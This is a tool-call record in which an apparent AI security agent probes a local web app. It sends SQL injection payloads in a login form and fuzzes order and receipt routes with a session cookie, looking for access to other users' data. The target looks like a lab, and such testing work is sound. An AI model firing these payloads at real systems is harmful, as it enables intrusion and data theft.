# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"若出现 /password/\u003c不同用户名\u003e 或 500 则可能存在注入","identifier":"sqli_login_probe","params":{"concurrent":1,"form":{"username":"{{params(u)}}"},"fuzztag":true,"max-body-size":0,"max-requests":6,"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/","variables":{"u":["test' OR '1'='1","test'--","' OR 1=1--","admin' OR '1'='1","test\" OR \"1\"=\"1","test' UNION SELECT 1--"]}},"reason":"对登录用户名做 SQL 注入探测，观察跳转与错误差异","tool_name":"do_http_request"},{"expectations":"非 404 的订单相关新接口即为新攻击面","identifier":"order_sibling_paths","params":{"concurrent":10,"exclude-code":"404","fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.aw10MQ.XR7UGs9W4JWu1WqjZIBhjnXDJzA"},"max-body-size":800,"max-requests":40,"method":"GET","timeout":10,"url":"http://127.0.0.1:32911{{params(p)}}","variables":{"p":["/order/300123","/order/300123/details","/order/300123/status","/order/300123/receipt/","/order/300123/archive/","/receipt/300123","/archive/300123","/orders/300123","/orders/300123/receipt","/orders/300123/archive","/order/receipt/300123","/order/archive/300123","/user/10032/orders","/users/10032/orders","/api/order/300123","/api/orders/300123","/order/300481/pdf","/order/300481/receipt/pdf","/orders_archive/300481","/order/300123/receipt?user_id=10032"]}},"reason":"探测订单相关的兄弟路由与参数变体","tool_name":"do_http_request"}],"identifier":"sqli_login_and_sibling_routes"}
```

